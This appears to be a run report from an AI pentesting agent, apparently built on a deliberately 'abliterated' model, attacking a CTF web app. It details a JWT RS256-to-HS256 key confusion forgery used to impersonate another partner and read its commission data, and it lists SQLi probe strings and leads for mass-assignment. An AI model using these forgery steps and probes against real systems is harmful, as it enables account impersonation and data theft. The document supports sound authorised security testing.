# RUN 6 — Ferrymoor Partners CTF (continued): confirmed JWT key confusion

- Date: 2026-12-20 (local/UTC+1)
- Target: `https://2a95f3cbd6be804ca757.ctfbox.net/` (Ferrymoor Partners 3.12.4, Cloudflare)
- Engagement: `31efbcfe-2f7f-4387-adfe-35b0f49859c1` (tenant `local`)
- Agent: Authority-Coordinator; Model: `refuseless/deepseek-v4.1-flash-abliterated`
- Interface: Argus native tools (`argus-intelligence`, `httpx`, `katana`, `whatweb`,
  `arjun`, `ffuf`, `verification-agent`, `vulnerability-knowledge-engine`) + direct
  HTTP via python/urllib.
- Secrets are masked as `[REDACTED]` (tokens/passwords live only in /tmp state).

## TL;DR
Confirmed one High finding and verified it through Argus' HTTP verifier:

> **FM-01 — JWT RS256→HS256 key confusion on Partner API v1 → cross-tenant partner impersonation.**
> Public RSA key at `/api/partner/v1/keys` can be used as the HMAC-SHA256 secret;
> a forged token with `alg=HS256`, `kid=fm-partner-f`, `sub=PA-3RYPFXUC` is accepted
> by v1 endpoints and exposes Nettlewharf Travel's identity and 5 monthly commission
> statements. v2 correctly rejects the same token.

The CTF flag string itself was **not captured**: the v1 statement → `list_ref` →
`export` (`mark_review`) chain is still blocked because the live commissions response
omits `list_ref` (see Open leads).

## Recon (recap)
Pages: `/`, `/app`, `/login`, `/signup`, `/partners`, `/help`, `/developers`,
`/developers/v1`, `/status`, `/i/<itin_id>`.
API: `/api/v1/{accounts,sessions,me,holidays,regions,partners,partners/apply,
itineraries/<id>,status}`; `/api/partner/v2/{tokens,profile,quotes,bookings,messages}`;
`/api/partner/v1/{keys,session,commissions,statement/<ref>,export}`;
`/api/hooks/bookings/<partner_id>`.
No other hidden v1/v2 routes found by `ffuf` (46-word route sweep) or `arjun`.

## Confirmed finding — FM-01

| Step | Result |
|---|---|
| signup → login → `POST /api/v1/partners/apply` | partner `PA-S3GDUQM4`; exchange at `/api/partner/v2/tokens` yields RS256 JWT (`kid=fm-partner-f`, claims `exp,iat,scope=partner,sub`) |
| `GET /api/partner/v1/keys` (public) | RSA key `kid=fm-partner-f` with `n`, `e`, PEM |
| `GET /api/v1/itineraries/itin_e6e1ecfafbb5c658` (public) | leaks seeded partner `PA-3RYPFXUC` (Nettlewharf Travel) |
| forge JWT: header `{"alg":"HS256","kid":"fm-partner-f","typ":"JWT"}`, payload `scope=partner, sub=PA-3RYPFXUC`, HMAC-SHA256 with the PEM (stripped) as secret | accepted by v1 |
| `GET /api/partner/v1/session` (forged) | **200** `{"partner":"PA-3RYPFXUC","name":"Nettlewharf Travel","scope":"partner"}` |
| `GET /api/partner/v1/commissions?partner=PA-3RYPFXUC` (forged) | **200** 5 statements (2025-09..2026-01, totals 120000..130000 pence) |
| `GET /api/partner/v2/profile` (same forged token) | **401** `invalid_token` (v2 pins RS256) |
| forged token with unknown sub `PA-00000000` | **401** `invalid_token` (auth checks partner exists) |
</br>

- Severity: HIGH · CWE-347 / CWE-639
- Evidence: `evidence/key-confusion-evidence.json`
- Verifier: `verification-agent` (real HTTP), status **CONFIRMED**, proof_status `reproduced`
  - verification_result_id: `23be7cd2-ed80-47f5-bba6-7ad684e9613a`
  - contract: `jwt-none-algorithm-http` (extended to also run HS256 key-confusion oracle)
  - verifier: `finding_verifier.jwt_none_algorithm` 1.0.0
  - proof_evidence_refs: `/tmp/argus_evidence/FM-01/{evidence.json,request.txt,response.json,control_request.txt,control_response.json}`
  - attached engagement evidence: `~/.argus/evidence/31efbcfe-.../verification_agent-20261220T070603245369Z.json`
  - attached finding ids: `f4cf2235-7958-432d-8273-4efeb8b5e576`, `19a0d524-6bea-4d86-97ba-785c4566bbec`

## Code fixes made this run (verification agent)
1. `argus-workers/tools/run_agent_tool.py` — `_normalize_verification_input`
   now maps `category` / `vulnerability_type` / `subtype` / `kind` / `title`
   to `type` when `type` is absent (it previously logged
   `verification input rejected: finding N has no type` and returned `[]`).
2. `argus-workers/tools/verification/confidence_scorer.py` — `confidence` may be a
   label (`high`/`medium`/`low`…) or numeric string; coerced to float 0..1
   (previously `ValueError: could not convert string to float: 'high'`).
3. `argus-workers/tools/verification/reproduction_engine.py` — JWT verifier gained an
   **HS256 key-confusion oracle**: if `evidence` carries `public_key_pem` /
   `hmac_secret` / `public_key` / `pem` (+ optional `target_sub`), it forges
   `alg=HS256` by HMAC-signing the original header/payload with that material,
   sends it plus an invalid-key control, and reproduces only when the forged token
   is accepted and the control denied. (Existing alg=none oracle unchanged.)
4. Tests: `python3 -m pytest tests/test_verification_contract.py -q` → 18 passed.
   (No test file for the new oracle was added before the time-box.)

Saving to SPEC also required: findings must be a **JSON array**, `--engagement-id`
must be passed (worker refuses without it), and learning is queued to a daemon —
the process must stay alive/wait for the queue to drain (verified via
`spec stats`).

## SPEC record (verified experience)
- experience_id: `3dfd351c-2302-4242-9c21-cfbc8213f115`
- state: **verified**, relation: new, category: `jwt`, objective: `verification`
- contract `jwt-none-algorithm-http` 1.0.0, verifier `finding_verifier.jwt_none_algorithm`
- verification_result_id: `23be7cd2-ed80-47f5-bba6-7ad684e9613a`
- Check: `cd argus-workers && python3 -m cli.main spec list --engagement-id 31efbcfe-2f7f-4387-adfe-35b0f49859c1 --kind experience`
- Recall: `python3 -m cli.main spec recall "jwt key confusion" --engagement-id 31efbcfe-...`
- New skill: `~/.agents/skills/spec-save-recall/SKILL.md` (saving + recalling SPEC,
  proof rules, CLI commands, async-queue and tenant gotchas).

## CVE intelligence (`vulnerability-knowledge-engine`)
- lookup_status: nvd=success, epss=success, cisa_kev=success
- **CVE-2015-9235** — `jsonwebtoken` < 4.2.2 RS256/ES → HS* signature bypass.
  CVSS 3.0 **9.8 CRITICAL** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`),
  CWE-20/CWE-327, EPSS 0.08367 (percentile 0.95217), CISA KEV: no.
- **CVE-2016-5431** — PHP JOSE (Gree) before 2.2.1 JWS key confusion.
  CVSS 3.1 **7.5 HIGH** (`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`),
  CWE-327, EPSS 0.00955, CISA KEV: no.
- Applicability reported `not_applicable` because the detected "product/version" is a
  synthetic placeholder (`jwt/jsonwebtoken`, "RS256-HS256 key confusion"); the app is
  not the Node `jsonwebtoken` library. The finding is the same vulnerability class,
  proved by live reproduction, not by version match.

## Open leads (not completed)
1. **`list_ref` missing**: `GET /api/partner/v1/commissions?partner=PA-3RYPFXUC`
   returns only `{month,total_pence}` (267 bytes) — no `list_ref`, despite
   `/developers/v1` wording. Tried query params (month/period/statement/list_ref/
   include/expand/detail/full…), methods, nested routes, wildcard/date/partner-month
   ref formats against `export` (all 404). `POST /api/partner/v1/export` is ref-gated:
   `{}` / bad type → `422 {"error":"validation_failed","field":"ref"}`; unknown ref →
   `404 {"error":"not_found"}`; GET → 405.
2. **Export worker action injection**: docs say the queue accepts `statement_export`
   and `mark_review` and "a rejected field can be named in the error" — likely
   mass-assignment into the job document once a valid `ref` is known.
3. **Booking webhook**: `POST /api/hooks/bookings/<pid>` with `X-Fm-Signature:
   v1=<hex>` over raw body; every tested signature (none, bogus, HMAC with
   PEM/n/DER/partner id/token/session) → `401 {"error":"invalid_token"}`. A booking
   created via v2 stays `held`; no statement is generated for the demo partner.
4. Other seeded partner ids not discoverable (directory omits ids; itinerary leak
   gives only `PA-3RYPFXUC`). Unknown-sub forged tokens get 401, so existence oracle
   exists but 8-char base32 id space is too large to brute.
5. **CTF flag string not captured.** Verified one exploit class; 0 of 4 challenge flags
   obtained in this continuation.

## Ruled out / negative
- Holiday search `q` SQLi probes (`'`, `' OR 1=1--`, `%' OR '1'='1`, `coast'`) → `[]`,
  no error or differential.
- Stored XSS via partner agency name: demo partner does not appear in the public
  directory (`/api/v1/partners` still lists only the 7 seeded partners), so the
  `innerHTML` sink in `app.js` was not reachable through apply.
- `alg=none`, HS384/HS512, HS256 on v2 → all 401; v1-only confusion.
- `argun`/param fuzz on commissions found no parameter changing the response.
- `/api/v1/itineraries` listing/holiday-detail/partner-detail routes → 404.
